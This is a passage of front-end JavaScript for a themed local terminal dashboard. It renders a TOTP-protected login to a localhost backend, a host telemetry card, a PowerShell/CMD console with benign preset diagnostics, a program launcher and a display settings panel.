              body: JSON.stringify({ email: emailIn.value.trim(), passphrase: passIn.value, totpCode: totpIn.value.trim() })
            });
            const data = await r.json();
            passIn.value = '';
            if (!r.ok) {
              playHudSfx('tty-deny');
              statusMsg.textContent = data.error || 'Authentication denied.';
              if (r.status === 400 || /not initialized/i.test(String(data.error || ''))) {
                setupLink.style.display = 'inline-flex';
              }
              return;
            }
            playDeckSfx('tty-auth-ok');
            hostAuthState.authenticated = true;
            hostAuthState.csrfToken = data.csrfToken;
            hostAuthState.showAuthBox = false;
            await Promise.all([fetchHostSysinfo(false), fetchHostPwshState(), fetchHostPrograms(), fetchHostDirectory('')]);
            syncTerminalLockUi();
            renderBottomDockCards();
            printLine(`[HOST BRIDGE UNLOCKED] Cryptographic Admin Vault verified -> Real PowerShell ${hostAuthState.pwshState?.psVersion || '5.1'}, CMD, Directory & ${hostAuthState.programsData?.total || 28} PC Programs online!`, 'ok');
            renderCompanionBody();
          } catch (_err) {
            statusMsg.textContent = 'Localhost backend server not reachable — start `node backend/server.mjs 8765` on your PC.';
          }
        }
      }, [
        SEC.el('div', { className: 'cmd-deck-sec-lbl', text: 'ZERO-TRUST HOST BRIDGE AUTHENTICATION (LOCALHOST ONLY)' }),
        SEC.el('div', { className: 'cmd-auth-grid' }, [emailIn, passIn, totpIn]),
        SEC.el('div', { className: 'cmd-auth-actions' }, [
          SEC.el('button', { type: 'submit', className: 'cmd-mini-btn cmd-mini-btn--ok', text: 'VERIFY & LINK HOST PC' }),
          setupLink,
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'CANCEL', onClick: () => { hostAuthState.showAuthBox = false; renderCompanionBody(); } })
        ]),
        statusMsg
      ]);
      return form;
    }

    function renderCompanionBody() {
      // If Virtual Screen Display was embedded in deckBodyEl, detach cleanly before rebuilding other tabs (preserves all open Virtual OS windows!)
      if (vDisplayEl && vDisplayEl.parentNode === deckBodyEl) {
        deckBodyEl.removeChild(vDisplayEl);
      }
      deckBodyEl.textContent = '';
      if (hostAuthState.showAuthBox && !hostAuthState.authenticated) {
        deckBodyEl.appendChild(renderHostAuthCard());
      }

      const kv = (k, v) => SEC.el('div', { className: 'cmd-kv-row' }, [
        SEC.el('span', { className: 'cmd-kv-k', text: k }),
        SEC.el('span', { className: 'cmd-kv-v', text: String(v ?? 'N/A') })
      ]);

      // TAB 0: OPTIONAL VIRTUAL SCREEN DISPLAY (REAL DESKTOP MONITOR + FULL MODE + APPS + HUD PANEL DRAWERS)
      if (activeDeckTab === 'vdisplay') {
        vDisplayVisible = true;
        topVDisplayBtn.classList.add('is-active');
        if (!vDisplayFull) {
          vDisplayEl.classList.remove('is-hidden', 'is-fullscreen');
          deckBodyEl.appendChild(vDisplayEl);
          playVirtualOsBoot(false, () => {
            ensureDefaultVirtualWindows();
            applyVDisplayConfigToDom();
          });
          requestAnimationFrame(() => applyVDisplayConfigToDom());
        } else {
          deckBodyEl.appendChild(
            SEC.el('div', { className: 'cmd-deck-card' }, [
              SEC.el('div', { className: 'cmd-deck-sec-lbl', text: '📺 VIRTUAL SCREEN DISPLAY ACTIVE IN FULL SCREEN MODE' }),
              SEC.el('div', { className: 'cmd-action-row' }, [
                SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '◧ EXIT FULL SCREEN', onClick: () => setVDisplayFullscreen(false) }),
                SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--amber', text: 'HIDE VIRTUAL DISPLAY', onClick: () => toggleVirtualDisplay(false) })
              ])
            ])
          );
        }
        return;
      }

      // TAB 1: SYSMON / NEOFETCH
      if (activeDeckTab === 'sysmon') {
        const si = hostAuthState.sysinfo;
        const fps = global.FS_HOLO ? global.FS_HOLO.getFps() : 60;
        const satsCount = cachedSatFeed ? cachedSatFeed.length : (global.FS_HOLO && global.FS_HOLO.getSatellites ? global.FS_HOLO.getSatellites().length : 0);
        const aesTxt = global.FS_SOURCE_GUARD && global.FS_SOURCE_GUARD.isAesVerified() ? 'AES-256-GCM VERIFIED' : 'AES-256-GCM READY';

        deckBodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: si ? `REAL HOST HARDWARE & OS TELEMETRY // ${si.hostname.toUpperCase()}` : 'FS-OS // NEOFETCH & BROWSER TELEMETRY' }));
        deckBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-deck-card' }, [
            kv('OPERATOR / STUDIO', 'Team White Hat // FuturisticSoftwares'),
            kv('HOST MACHINE', si ? `${si.hostname} (${si.username})` : 'Browser Sandbox (Authenticate for Host PC)'),
            kv('OPERATING SYSTEM', si ? `${si.osType} ${si.osRelease} (${si.arch})` : `${navigator.platform || 'Client OS'}`),
            kv('PROCESSOR', si ? `${si.cpuModel} (${si.cpuCores} Cores @ ${si.cpuSpeedMhz} MHz)` : `${navigator.hardwareConcurrency || 'N/A'} Logical Cores`),
            kv('CPU / MEMORY', si ? `CPU ${si.cpuLoadPct}% • RAM ${si.memUsedGb} / ${si.memTotalGb} GB (${si.memUsedPct}%)` : `HUD Render ${fps} FPS • Viewport ${global.innerWidth}x${global.innerHeight}`),
            kv('UPTIME / RUNTIME', si ? `${Math.floor(si.uptimeSec / 3600)}h ${Math.floor((si.uptimeSec % 3600) / 60)}m • Node ${si.nodeVersion}` : `Session ${Math.floor(performance.now() / 1000)}s`),
            kv('ORBITAL / DEFENSE', `${satsCount} Live 3D Satellites • ${aesTxt}`),
            kv('ACTIVE CWD', si ? si.cwd : '/home/whitehat/futuristicsoftwares')
          ])
        );

        deckBodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: 'AGENTIC QUICK LAUNCHERS (LOCALHOST AUTHENTICATED)' }));
        deckBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-action-row' }, [
            ['open google browser', '🌐 GOOGLE BROWSER'],
            ['open powershell', '⚡ POWERSHELL'],
            ['open cmd', '▣ CMD'],
            ['files', '📁 DIRECTORY'],
            ['open explorer', '📂 EXPLORER'],
            ['open notepad', '📝 NOTEPAD'],
            ['open calc', '🧮 CALC'],
            ['open code', '💻 VS CODE']
          ].map(([cmdStr, lbl]) =>
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: lbl, onClick: () => executeCommand(cmdStr) })
          ))
        );
        return;
      }

      // TAB 2: DYNAMIC REAL POWERSHELL (APPLIES HOST CUSTOM $PROFILE ONLY WHEN DETECTED; CLEAN STOCK POWERSHELL OTHERWISE!) & CMD
      if (activeDeckTab === 'shell') {
        const isCmd = consoleSubMode === 'cmd';
        const ps = hostAuthState.pwshState;
        const hasCustomProfile = !isCmd && Boolean(ps && ps.hasCustomProfile);
        const activeCwd = hostAuthState.cwd || ps?.cwd || 'C:\\Users\\Operator';
        const userDisp = ps?.username || hostAuthState.sysinfo?.username || 'Operator';
        const hostDisp = ps?.computerName || hostAuthState.sysinfo?.hostname || 'WORKSTATION';
        const shellDisp = ps?.shellLabel || 'PowerShell';
        const loadMsDisp = ps?.profileLoadMs != null ? ps.profileLoadMs : 0;
        const liveCmdPrompt = `${activeCwd}>`;
        const liveStockPrompt = `PS ${activeCwd}>`;

        const formatCustomPromptLines = (cwdPath) => {
          const rawP = String(ps?.customPromptRaw || '').trim();
          if (!rawP) return { topLines: [], inputPrefix: `PS ${cwdPath}>` };
          const replaced = ps?.cwd ? rawP.split(ps.cwd).join(cwdPath) : rawP;
          const pLines = replaced.split(/\r?\n/).filter((l) => l.length > 0);
          if (pLines.length >= 2) {
            return { topLines: pLines.slice(0, -1), inputPrefix: pLines[pLines.length - 1] };
          }
          return { topLines: [], inputPrefix: pLines[0] || `PS ${cwdPath}>` };
        };

        const renderStyledCustomTopLine = (lineText) => {
          const m = lineText.match(/^([┌╭╭─═+\-\w*!@#]+)\(([^)]+)\)(-\[)([^\]]+)(\].*)$/);
          if (m) {
            return SEC.el('div', { className: 'cmd-whd-prompt-top' }, [
              SEC.el('span', { className: 'cmd-whd-red', text: `${m[1]}(` }),
              SEC.el('span', { className: 'cmd-whd-cyan', text: m[2] }),
              SEC.el('span', { className: 'cmd-whd-red', text: `)${m[3]}` }),
              SEC.el('span', { className: 'cmd-whd-cyan', text: m[4] }),
              SEC.el('span', { className: 'cmd-whd-red', text: m[5] })
            ]);
          }
          return SEC.el('div', { className: 'cmd-whd-prompt-top cmd-whd-cyan', text: lineText });
        };

        const renderStyledCustomPrefix = (prefixText) => {
          const m = prefixText.match(/^([└╰─+\s]+)([$#>%]+.*)$/);
          if (m) {
            return [
              SEC.el('span', { className: 'cmd-whd-red', text: m[1] }),
              SEC.el('span', { className: 'cmd-whd-green', text: m[2] })
            ];
          }
          return [SEC.el('span', { className: 'cmd-whd-green', text: prefixText })];
        };

        const buildDynamicCustomBanner = () => {
          const wrap = SEC.el('div', { className: 'cmd-pwsh-banner' });
          const rawLines = String(ps?.customBannerRaw || '').split(/\r?\n/);
          let asciiBuf = [];
          const flushAscii = () => {
            if (!asciiBuf.length) return;
            wrap.appendChild(SEC.el('pre', { className: 'cmd-whd-ascii', text: asciiBuf.join('\n') }));
            asciiBuf = [];
          };
          const metaRows = [];
          const flushMeta = () => {
            if (!metaRows.length) return;
            wrap.appendChild(SEC.el('div', { className: 'cmd-whd-meta' }, metaRows.splice(0, metaRows.length)));
          };

          rawLines.forEach((ln) => {
            if (/[█╔╗╚╝║═▓▒░]/.test(ln)) {
              flushMeta();
              asciiBuf.push(ln);
              return;
            }
            flushAscii();
            const trimmed = ln.trim();
            if (!trimmed) return;
            const metaMatch = trimmed.match(/^(\[\s*[^\]]+\s*\])\s+(.+)$/);
            if (metaMatch) {
              metaRows.push(SEC.el('div', { className: 'cmd-whd-meta-row' }, [
                SEC.el('span', { className: 'cmd-whd-meta-k', text: metaMatch[1] }),
                SEC.el('span', { className: 'cmd-whd-meta-v', text: metaMatch[2] })
              ]));
              return;
            }
            flushMeta();
            if (/^((https?:\/\/)?(www\.)?[a-z0-9-]+\.[a-z]{2,}\/\S+|@\w+)$/i.test(trimmed)) {
              wrap.appendChild(SEC.el('div', { className: 'cmd-whd-ig', text: trimmed }));
            } else {
              wrap.appendChild(SEC.el('div', { className: 'cmd-whd-load', text: ln }));
            }
          });
          flushAscii();
          flushMeta();
          if (loadMsDisp > 0 && !/Loading personal and system profiles/i.test(ps?.customBannerRaw || '')) {
            wrap.appendChild(SEC.el('div', { className: 'cmd-whd-load', text: `Loading personal and system profiles took ${loadMsDisp}ms.` }));
          }
          return wrap;
        };

        deckBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-deck-toolbar' }, [
            SEC.el('div', { className: 'cmd-action-row' }, [
              SEC.el('button', {
                type: 'button',
                className: `cmd-mini-btn${!isCmd ? ' is-active' : ''}`,
                text: `⚡ ${shellDisp.toUpperCase()}`,
                onClick: () => enterPowerShellConsole('')
              }),
              SEC.el('button', {
                type: 'button',
                className: `cmd-mini-btn${isCmd ? ' is-active' : ''}`,
                text: '▣ CMD PROMPT',
                onClick: () => enterCmdConsole('')
              }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '↻ GIT/NPM UPDATE', title: 'Auto-backup & pull latest updates from GitHub TerminalDeck & TerminalDeck-WebUI repos', onClick: () => runDeckRepoUpdate('all', 'all') }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'PYTHON', title: 'Check Python 3 & pip runtime on host PC', onClick: () => runHostShellCommand('powershell', 'python --version; pip --version') }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'NODE/NPM', title: 'Check Node.js & npm version on host PC', onClick: () => runHostShellCommand('powershell', 'node -v; npm -v') }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'GIT', title: 'Show Git version & current repo status', onClick: () => runHostShellCommand('powershell', 'git --version; git status -sb') }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'GET-PROCESS', onClick: () => runHostShellCommand('powershell', 'Get-Process | Sort-Object CPU -Descending | Select-Object -First 12 Name,Id,CPU,WS | Format-Table -AutoSize') }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'IPCONFIG', onClick: () => runHostShellCommand(isCmd ? 'cmd' : 'powershell', 'ipconfig') }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'POP OUT WIN', onClick: () => launchHostApp(isCmd ? 'cmd' : 'powershell') }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'CLEAR', onClick: () => { shellExecLog.length = 0; renderCompanionBody(); renderBottomDockCards(); } })
            ])
          ])
        );

        const CYBERDECK_WHD_FALLBACK = {
          hasCustomProfile: true,
          shellLabel: 'PowerShell 7.4 // CyberDeckOS',
          loadMs: 38,
          cwd: '~',
          customBannerRaw: [
            '██╗    ██╗██╗  ██╗██╗████████╗███████╗██╗  ██╗ █████╗ ████████╗██████╗ ███████╗██╗   ██╗',
            '██║    ██║██║  ██║██║╚══██╔══╝██╔════╝██║  ██║██╔══██╗╚══██╔══╝██╔══██╗██╔════╝██║   ██║',
            '██║ █╗ ██║███████║██║   ██║   █████╗  ███████║███████║   ██║   ██║  ██║█████╗  ██║   ██║',
            '██║███╗██║██╔══██║██║   ██║   ██╔══╝  ██╔══██║██╔══██║   ██║   ██║  ██║██╔══╝  ╚██╗ ██╔╝',
            '╚███╔███╔╝██║  ██║██║   ██║   ███████╗██║  ██║██║  ██║   ██║   ██████╔╝███████╗ ╚████╔╝ ',
            ' ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝   ╚═╝   ╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝   ╚═════╝ ╚══════╝  ╚═══╝  ',
            'x.com/TeamWhiteHatDev',
            '[ USER   ] whitehat',
            '[ SYSTEM ] CYBERDECKOS',
            '[ SHELL  ] PowerShell 7.4 // CyberDeckOS',
            '[ STATUS ] Online'
          ].join('\n'),
          customPromptRaw: '┌──F*ckTh3Syst3m(whitehat@CYBERDECKOS)-[~]\n└─$'
        };
        const useWHDDefault = !isCmd && !hasCustomProfile;
        const bannerEl = isCmd
          ? SEC.el('div', { className: 'cmd-pwsh-banner', text: ps?.cmdBanner || 'Microsoft Windows [Version 10.0.26100]\n(c) Microsoft Corporation. All rights reserved.' })
          : hasCustomProfile
          ? buildDynamicCustomBanner()
          : renderSharedCustomBanner(CYBERDECK_WHD_FALLBACK);

        const screenEl = SEC.el('div', { className: 'cmd-pwsh-screen', role: 'log' }, [bannerEl]);

        const frag = document.createDocumentFragment();
        shellExecLog.forEach((entry) => {
          let entryNodes;
          if (isCmd) {
            entryNodes = [SEC.el('div', { className: 'cmd-pwsh-cmdline', text: `${entry.cwd || activeCwd}> ${entry.command}` })];
          } else if (hasCustomProfile) {
            const pr = formatCustomPromptLines(entry.cwd || activeCwd);
            entryNodes = [
              ...pr.topLines.map((tl) => renderStyledCustomTopLine(tl)),
              SEC.el('div', { className: 'cmd-pwsh-cmdline' }, [
                ...renderStyledCustomPrefix(pr.inputPrefix),
                SEC.el('span', { text: ` ${entry.command}` })
              ])
            ];
          } else {
            entryNodes = [SEC.el('div', { className: 'cmd-pwsh-cmdline', text: `PS ${entry.cwd || activeCwd}> ${entry.command}` })];
          }
          if (entry.stdout) entryNodes.push(SEC.el('pre', { className: 'cmd-pwsh-stdout', text: entry.stdout }));
          if (entry.stderr) entryNodes.push(SEC.el('pre', { className: 'cmd-pwsh-stderr', text: entry.stderr }));
          frag.appendChild(SEC.el('div', { className: 'cmd-pwsh-entry' }, entryNodes));
        });
        screenEl.appendChild(frag);

        const psDirectInput = SEC.el('input', {
          type: 'text',
          id: 'cmd-pwsh-direct-input',
          className: 'cmd-pwsh-input',
          placeholder: isCmd
            ? 'Type Windows CMD command and press Enter...'
            : `Type ${shellDisp} command (e.g. $PSVersionTable, Get-Process, ls) and press Enter...`,
          autocomplete: 'off',
          spellcheck: 'false'
        });
        psDirectInput.addEventListener('focus', () => { lastFocusedInput = psDirectInput; syncKbdTargetLabel(); });

        const activeCustomPrompt = hasCustomProfile
          ? formatCustomPromptLines(activeCwd)
          : (useWHDDefault ? formatSharedCustomPrompt(CYBERDECK_WHD_FALLBACK, activeCwd === 'C:\\Users\\Operator' ? '~' : activeCwd) : null);
        const psDirectForm = SEC.el('form', {
          className: 'cmd-pwsh-inputwrap',
          onSubmit: (e) => {
            e.preventDefault();
            const val = psDirectInput.value.trim();
            if (!val) return;
            psDirectInput.value = '';
            runHostShellCommand(isCmd ? 'cmd' : 'powershell', val);
          }
        }, [
          ...(activeCustomPrompt ? activeCustomPrompt.topLines.map((tl) => renderStyledCustomTopLine(tl)) : []),
          SEC.el('div', { className: 'cmd-pwsh-inputbar' }, [
            SEC.el('span', { className: 'cmd-pwsh-prompt' }, isCmd
              ? [document.createTextNode(liveCmdPrompt)]
              : hasCustomProfile && activeCustomPrompt
              ? renderStyledCustomPrefix(activeCustomPrompt.inputPrefix)
              : [document.createTextNode(liveStockPrompt)]
            ),
            psDirectInput,
            SEC.el('button', { type: 'submit', className: 'cmd-mini-btn cmd-mini-btn--ok', text: 'RUN ↵' })
          ])
        ]);

        const consoleModeCls = isCmd ? ' is-cmd-mode' : hasCustomProfile ? ' is-custom-profile' : ' is-stock-pwsh';
        const consoleStatusLabel = isCmd
          ? (hostAuthState.authenticated ? 'WINDOWS CMD // LIVE HOST SHELL' : 'WINDOWS CMD // AUTH HOST TO RUN')
          : hasCustomProfile
          ? 'CUSTOM $PROFILE // LIVE HOST SHELL'
          : (hostAuthState.authenticated ? 'STOCK POWERSHELL // LIVE HOST SHELL' : 'STOCK POWERSHELL // AUTH HOST TO RUN');

        const consoleBox = SEC.el('div', { className: `cmd-pwsh-console${consoleModeCls}` }, [
          SEC.el('div', { className: 'cmd-pwsh-titlebar' }, [
            SEC.el('div', { className: 'cmd-pwsh-badge' }, [
              SEC.el('span', { className: 'cmd-pwsh-icon', text: isCmd ? 'C:\\>' : '>_' }),
              SEC.el('span', {
                text: isCmd
                  ? `Command Prompt — ${hostDisp}`
                  : `${shellDisp} (${ps?.psEdition || 'Standard'}) — ${userDisp}@${hostDisp}${ps?.hostPid ? ` [PID ${ps.hostPid}]` : ''}`
              })
            ]),
            SEC.el('span', { text: consoleStatusLabel })
          ]),
          screenEl,
          psDirectForm
        ]);

        deckBodyEl.appendChild(consoleBox);
        screenEl.scrollTop = screenEl.scrollHeight;
        return;
      }

      // TAB 3B: UNIVERSAL HOST PC PROGRAM LAUNCHER & START-MENU APP CATALOG
      if (activeDeckTab === 'programs') {
        const builtins = hostAuthState.programsData?.builtins || [
          { key: 'chrome', name: 'Google Chrome', category: 'Browsers' },
          { key: 'edge', name: 'Microsoft Edge', category: 'Browsers' },
          { key: 'firefox', name: 'Mozilla Firefox', category: 'Browsers' },
          { key: 'brave', name: 'Brave Browser', category: 'Browsers' },
          { key: 'powershell', name: 'Windows PowerShell', category: 'Terminals & Dev' },
          { key: 'wt', name: 'Windows Terminal', category: 'Terminals & Dev' },
          { key: 'cmd', name: 'Command Prompt (CMD)', category: 'Terminals & Dev' },
          { key: 'code', name: 'Visual Studio Code', category: 'Terminals & Dev' },
          { key: 'explorer', name: 'File Explorer', category: 'System Tools' },
          { key: 'taskmgr', name: 'Task Manager', category: 'System Tools' },
          { key: 'resmon', name: 'Resource Monitor', category: 'System Tools' },
          { key: 'control', name: 'Control Panel', category: 'System Tools' },
          { key: 'settings', name: 'Windows Settings', category: 'System Tools' },
          { key: 'devmgmt', name: 'Device Manager', category: 'System Tools' },
          { key: 'eventvwr', name: 'Event Viewer', category: 'System Tools' },
          { key: 'services', name: 'Windows Services', category: 'System Tools' },
          { key: 'diskmgmt', name: 'Disk Management', category: 'System Tools' },
          { key: 'msinfo32', name: 'System Information', category: 'System Tools' },
          { key: 'ncpa', name: 'Network Connections', category: 'System Tools' },
          { key: 'firewall', name: 'Windows Defender Firewall', category: 'System Tools' },
          { key: 'notepad', name: 'Notepad', category: 'Utilities' },
          { key: 'calc', name: 'Calculator', category: 'Utilities' },
          { key: 'paint', name: 'Microsoft Paint', category: 'Utilities' },
          { key: 'snip', name: 'Snipping Tool', category: 'Utilities' }
        ];
        const installed = hostAuthState.programsData?.installed || [];
        const allProgs = [...builtins, ...installed];

        const searchIn = SEC.el('input', {
          type: 'text',
          className: 'cmd-search-input',
          placeholder: 'Filter installed PC programs or type any app name...',
          value: progSearchQuery,
          onInput: (e) => {
            progSearchQuery = e.target.value;
            renderCompanionBody();
          }
        });

        deckBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-deck-toolbar' }, [
            SEC.el('span', { className: 'cmd-deck-sec-lbl', text: `HOST COMPUTER PROGRAMS & SYSTEM LAUNCHER (${allProgs.length} AVAILABLE)` }),
            SEC.el('div', { className: 'cmd-action-row' }, [
              searchIn,
              ...(hostAuthState.authenticated ? [SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '↻ RESCAN PC', onClick: () => fetchHostPrograms() })] : [])
            ])
          ])
        );

        const cats = ['ALL', 'Browsers', 'Terminals & Dev', 'System Tools', 'Utilities', 'Installed PC Apps'];
        deckBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-action-row' }, cats.map((cat) =>
            SEC.el('button', {
              type: 'button',
              className: `cmd-mini-btn${progCategoryFilter === cat ? ' is-active' : ''}`,
              text: cat.toUpperCase(),
              onClick: () => {
                progCategoryFilter = cat;
                renderCompanionBody();
              }
            })
          ))
        );

        const q = progSearchQuery.trim().toLowerCase();
        const filtered = allProgs.filter((p) => {
          if (progCategoryFilter !== 'ALL' && p.category !== progCategoryFilter) return false;
          if (q && !`${p.name} ${p.key} ${p.category}`.toLowerCase().includes(q)) return false;
          return true;
        });

        const grid = SEC.el('div', { className: 'cmd-programs-grid' });
        const frag = document.createDocumentFragment();
        filtered.slice(0, 90).forEach((p) => {
          frag.appendChild(
            SEC.el('div', { className: 'cmd-prog-card' }, [
              SEC.el('span', { className: 'cmd-prog-card__cat', text: p.category }),
              SEC.el('span', { className: 'cmd-prog-card__name', text: p.name }),
              SEC.el('button', {
                type: 'button',
                className: 'cmd-mini-btn cmd-mini-btn--ok',
                text: '▶ LAUNCH',
                onClick: () => launchHostApp(p.key)
              })
            ])
          );
        });
        grid.appendChild(frag);
        deckBodyEl.appendChild(grid);
        return;
      }

      // TAB 9: CYBERDECK SETTINGS STUDIO (THEME, FONT SIZE, FONT TEXT, FONT COLORS, OPACITY, CURSOR, ECO & LAYOUT!)
      if (activeDeckTab === 'settings') {
        deckBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-deck-toolbar' }, [
            SEC.el('span', { className: 'cmd-deck-sec-lbl', text: '⚙ CYBERDECK TERMINAL CONFIGURATION STUDIO (INSTANT APPLY)' }),
            SEC.el('button', {
              type: 'button',
              className: 'cmd-mini-btn cmd-mini-btn--amber',
              text: '↻ RESET DEFAULTS',
              onClick: () => {
                deckPrefs = { ...DEFAULT_DECK_PREFS };
                saveDeckPrefs();
                applyDeckPrefsToDom();
                renderCompanionBody();
                renderBottomDockCards();
                printLine('[CONFIG] Cyberdeck settings restored to factory defaults.', 'ok');
              }
            })
          ])
        );

        // 1. Cyberdeck Theme Selector (8 Built-in Themes)
        deckBodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: '01 // TERMINAL DECK THEME PRESETS' }));
        const themeGrid = SEC.el('div', { className: 'cmd-theme-grid' }, Object.entries(DECK_THEMES).map(([id, t]) => {
          const dot = SEC.el('span', { className: 'cmd-swatch-dot' });
          dot.style.backgroundColor = t.accent;
          return SEC.el('button', {
            type: 'button',
            className: `cmd-theme-btn${deckPrefs.theme === id ? ' is-active' : ''}`,
            onClick: () => {
              deckPrefs.theme = id;
              deckPrefs.accentColor = t.accent;
              deckPrefs.fontColor = t.fg;
              saveDeckPrefs();
              applyDeckPrefsToDom();
              renderCompanionBody();
              renderBottomDockCards();
              playDeckSfx('tty-exec');
            }
          }, [
            dot,
            SEC.el('span', { text: t.name })
          ]);
        }));
        deckBodyEl.appendChild(themeGrid);

        // 2. Typography & Color Controls
        const fontSizeValLbl = SEC.el('strong', { text: `${deckPrefs.fontSize}px` });
        const fontSizeRange = SEC.el('input', {
          type: 'range',
          id: 'cmd-set-fontsize',
          min: '10',
          max: '18',
          step: '1',
          value: String(deckPrefs.fontSize),
          onInput: (e) => {
            deckPrefs.fontSize = Number(e.target.value);
            fontSizeValLbl.textContent = `${deckPrefs.fontSize}px`;
            saveDeckPrefs();
            applyDeckPrefsToDom();
            renderBottomDockCards();
          }
        });

        const fontSelect = SEC.el('select', {
          id: 'cmd-set-fontfamily',
          className: 'cmd-setting-select',
          onChange: (e) => {
            deckPrefs.fontFamily = e.target.value;
            saveDeckPrefs();
            applyDeckPrefsToDom();
          }
        }, Object.entries(DECK_FONTS).map(([k, f]) => {
          const opt = SEC.el('option', { value: k, text: f.label });
          if (deckPrefs.fontFamily === k) opt.selected = true;
          return opt;
        }));

        const fontColorPicker = SEC.el('input', {
          type: 'color',
          id: 'cmd-set-fontcolor',
          value: deckPrefs.fontColor,
          onInput: (e) => {
            deckPrefs.fontColor = e.target.value;
            saveDeckPrefs();
            applyDeckPrefsToDom();
          }
        });

        const accentColorPicker = SEC.el('input', {
          type: 'color',
          id: 'cmd-set-accentcolor',
          value: deckPrefs.accentColor,
          onInput: (e) => {
            deckPrefs.accentColor = e.target.value;
            saveDeckPrefs();
            applyDeckPrefsToDom();
          }
        });

        const opacityValLbl = SEC.el('strong', { text: `${deckPrefs.opacity}%` });
        const opacityRange = SEC.el('input', {
          type: 'range',
          min: '78',
          max: '100',
          step: '1',
          value: String(deckPrefs.opacity),
          onInput: (e) => {
            deckPrefs.opacity = Number(e.target.value);
            opacityValLbl.textContent = `${deckPrefs.opacity}%`;
            saveDeckPrefs();
            applyDeckPrefsToDom();
          }
        });

        const densitySel = SEC.el('select', {
          className: 'cmd-setting-select',
          onChange: (e) => {
            deckPrefs.density = e.target.value;
            saveDeckPrefs();
            applyDeckPrefsToDom();
          }
        }, [['compact', 'Compact'], ['normal', 'Normal'], ['relaxed', 'Relaxed']].map(([k, l]) => {
          const o = SEC.el('option', { value: k, text: l });
          if (deckPrefs.density === k) o.selected = true;
          return o;
        }));

        const cursorSel = SEC.el('select', {
          className: 'cmd-setting-select',
          onChange: (e) => {
            deckPrefs.cursorStyle = e.target.value;
            saveDeckPrefs();
            applyDeckPrefsToDom();
          }
        }, [['block', 'Block ▋'], ['underline', 'Underline _'], ['beam', 'Beam |']].map(([k, l]) => {
          const o = SEC.el('option', { value: k, text: l });
          if (deckPrefs.cursorStyle === k) o.selected = true;
          return o;
        }));

        const makeToggle = (label, key) =>
          SEC.el('div', { className: 'cmd-setting-row' }, [
            SEC.el('span', { text: label }),
            SEC.el('button', {
              type: 'button',
              className: `cmd-mini-btn${deckPrefs[key] ? ' cmd-mini-btn--ok is-active' : ''}`,
              text: deckPrefs[key] ? 'ON' : 'OFF',
              onClick: () => {
                deckPrefs[key] = !deckPrefs[key];
                saveDeckPrefs();
                applyDeckPrefsToDom();
                renderCompanionBody();
                renderBottomDockCards();
              }
            })
          ]);

        deckBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-settings-grid' }, [
            SEC.el('div', { className: 'cmd-deck-card' }, [
              SEC.el('div', { className: 'cmd-deck-sec-lbl', text: '02 // FONT TEXT, SIZE & COLORS' }),
              SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'Font Size' }), fontSizeRange, fontSizeValLbl]),
              SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'Font Text (Typeface)' }), fontSelect]),
              SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'Font Color (Custom)' }), fontColorPicker]),
              SEC.el('div', { className: 'cmd-swatch-row' }, DECK_COLOR_SWATCHES.map((hex) => {
                const sw = SEC.el('button', {
                  type: 'button',
                  className: `cmd-swatch-btn${deckPrefs.fontColor.toLowerCase() === hex.toLowerCase() ? ' is-active' : ''}`,
                  title: `Font color ${hex}`,
                  onClick: () => {
                    deckPrefs.fontColor = hex;
                    saveDeckPrefs();
                    applyDeckPrefsToDom();
                    renderCompanionBody();
                  }
                });
                sw.style.backgroundColor = hex;
                return sw;
              })),
              SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'HUD Accent Glow' }), accentColorPicker])
            ]),
            SEC.el('div', { className: 'cmd-deck-card' }, [
              SEC.el('div', { className: 'cmd-deck-sec-lbl', text: '03 // PERFORMANCE, LAYOUT & VISUAL FX' }),
              SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'Panel Opacity' }), opacityRange, opacityValLbl]),
              SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'Line Density' }), densitySel]),
              SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'Terminal Cursor' }), cursorSel]),
              makeToggle('Eco Lightning Speed (Pause BG Canvas)', 'ecoMode'),
              makeToggle('CRT Retro Scanline Overlay', 'crtOverlay'),
              makeToggle('Terminal Keystroke & Alert Audio SFX', 'sfx'),
              makeToggle('Auto-Scroll Terminal Buffer', 'autoScroll'),
              makeToggle('Left Hardware & Launcher Rail', 'showLeftRail'),
              makeToggle('Bottom Live Telemetry Dock', 'showBottomDock')
            ])
          ])
        );

        // 4. Real Mechanical Gaming Keyboard RGB Visual Lighting Customizer
        const kbdSpeedLbl = SEC.el('strong', { text: `${Number(deckPrefs.kbdRgbSpeed).toFixed(1)}x` });
        const kbdSpeedRange = SEC.el('input', {
          type: 'range',
          id: 'cmd-set-kbd-speed',
          min: '0.4',
          max: '2.5',
          step: '0.1',
          value: String(deckPrefs.kbdRgbSpeed),
